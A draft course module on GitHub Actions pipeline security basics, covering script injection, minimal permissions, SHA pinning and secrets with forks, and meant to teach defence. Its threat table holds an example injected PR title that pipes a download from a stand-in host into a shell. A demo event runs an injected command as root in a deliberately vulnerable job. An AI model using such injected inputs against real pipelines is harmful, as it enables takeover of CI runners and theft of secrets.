---
title: "Pipeline security: basics"
lang: en
track: cicd
kind: module
doc: basics
slug: 14-pipeline-security
part: 3
tags: [ci,security,github-actions,script-injection,oidc,pull-request-target,sha-pinning,least-privilege]
versions: "GitHub Actions, actions/checkout v7.0.1, aws-actions/configure-aws-credentials@v6, actionlint 1.7.12, act 0.2.99"
status: draft
updated: 2026-12-04
---

# Pipeline security: basics

🌐 [Русский](basics.ru.md) · **English**

**Levels:** [overview](overview.en.md) · **1. Basics** · [2. Advanced](advanced.en.md) · [3. Expert](expert.en.md) · [4. Quiz](quiz.en.md)

Builds on [06 · Secrets and environments](../06-secrets-and-environments/basics.en.md). The workflows were checked with actionlint 1.7.12 and run locally with act 0.2.99 (`act -P ubuntu-latest=catthehacker/ubuntu:act-latest`). The output shows act log lines (`[Workflow/job] | …`): on GitHub the log looks different, but the same steps run. Long paths are shortened to `…`. The PR event for act is given as a JSON file.

## Threat model

| Threat | What it looks like | Defense |
|---|---|---|
| Injection | the PR title `x"; curl evil.sh \| sh; echo "` gets into `run` | data through `env` |
| Someone else's code with your permissions | `pull_request_target` builds fork code with secrets | do not run PR code with secrets |
| A swapped action | the author (or an intruder) moves the `v3` tag to a malicious commit | SHA pinning |
| A leaked long-lived key | a cloud key in secrets, a log or an artifact | OIDC, minimal permissions |
| Excess permissions | `contents: write` for all jobs | `permissions: {}` + per-job permissions |

## Injection in run

`${{ … }}` is evaluated **before** the shell starts and inserted into the script text. The workflow from the overview with an event where the PR title contains a quote and a command:

```json
{"pull_request": {"title": "fix typo\"; echo \"INJECTED: running as $(id -un) in $PWD\"; echo \"", "head": {"ref": "fix"}, "base": {"ref": "main"}}}
```

```console
$ act pull_request -e evil.json
[Greet PR/safe      ]   | Thanks for the PR: fix typo"; echo "INJECTED: running as $(id -un) in $PWD"; echo "
[Greet PR/vulnerable]   | Thanks for the PR: fix typo
[Greet PR/vulnerable]   | INJECTED: running as root in /mnt/…/sec
[Greet PR/vulnerable]   |
[Greet PR/vulnerable] 🏁  Job succeeded
[Greet PR/safe      ] 🏁  Job succeeded
```

- In `vulnerable` the quote from the title closed the `echo` string, and the `echo "INJECTED…"` command ran as root on the runner. Instead of `echo` it could be anything: reading a token from the steps' environment, pushing to the repository, sending files out.
- In `safe` the value came through the `TITLE` environment variable: the shell got it as data, `$(id -un)` did not run.

actionlint finds such places:

```console
$ actionlint .github/workflows/greet.yml
.github/workflows/greet.yml:9:43: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. see https://docs.github.com/en/actions/reference/security/secure-use#good-practices-for-mitigating-script-injection-attacks for more details [expression]
```

## Minimal permissions

```yaml
permissions: {}          # workflow level: nothing by default
jobs:
  test:
    permissions:
      contents: read     # only what this job needs
```

`GITHUB_TOKEN` has default permissions (permissive or restricted — a repository and organization setting, see [06 · Secrets and environments](../06-secrets-and-environments/advanced.en.md)). An explicit `permissions` on the workflow replaces them; permissions not named explicitly become `none`.

## Pinning actions to a SHA

The `actions/checkout@v7` tag is a mutable reference. A full commit SHA is not:

```console
$ git ls-remote https://github.com/actions/checkout refs/tags/v7.0.1
3d3c42e5aac5ba805825da76410c181273ba90b1	refs/tags/v7.0.1
$ git ls-remote https://github.com/actions/setup-python refs/tags/v7.1.0
6d4fd22b20465ccc0f7354476588e8df7c9ca0e0	refs/tags/v7.1.0
```

```yaml
name: Pinned
on: push
permissions: {}
jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0
        with:
          python-version: "3.13"
      - run: python --version
```

```console
$ act push -W .github/workflows/pinned.yml
[Pinned/test]   ✅  Success - Main actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1
[Pinned/test]   ✅  Success - Main actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0
[Pinned/test]   | Python 3.13.18
[Pinned/test] 🏁  Job succeeded
```

- A **full** SHA (40 characters) is needed: a short one is not accepted.
- The `# v7.0.1` comment is for people; Dependabot (`package-ecosystem: github-actions`) updates both the SHA and the comment.
- The repository or organization settings can enable "Require actions to be pinned to a full-length commit SHA" — then workflows with tags do not run.

## Secrets and forks

| Event | Code | `GITHUB_TOKEN` | Secrets |
|---|---|---|---|
| `pull_request` from a repository branch | the PR | per settings | yes |
| `pull_request` from a fork | the PR | read-only | no |
| `pull_request_target` | the workflow from the default branch | the base repository's, with write | yes |

That is why `pull_request` is the safe choice for PR checks. In public repositories, the first PRs of new contributors wait for approval to run workflows by default.

## Common mistakes

- `${{ github.event.*.title }}`, `head_ref`, comment texts right in `run`.
- `permissions` not set — the job gets the default permissions.
- Actions by tag or, worse, by branch (`@main`).
- `pull_request_target` + a checkout of the PR code.
- Cloud keys in secrets instead of OIDC.

## Related materials

- [Advanced theory](advanced.en.md): OIDC, `pull_request_target`, persist-credentials
- [06 · Secrets and environments](../06-secrets-and-environments/basics.en.md) — secrets and masking
- [09 · Quality gates](../09-quality-gates/advanced.en.md) — Dependabot for actions

## Sources

- [GitHub Docs: Script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [GitHub Docs: Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)
- [GitHub Docs: Managing GitHub Actions settings for a repository](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/enabling-features-for-your-repository/managing-github-actions-settings-for-a-repository)
- [actionlint: untrusted inputs](https://github.com/rhysd/actionlint/blob/main/docs/checks.md#untrusted-inputs)
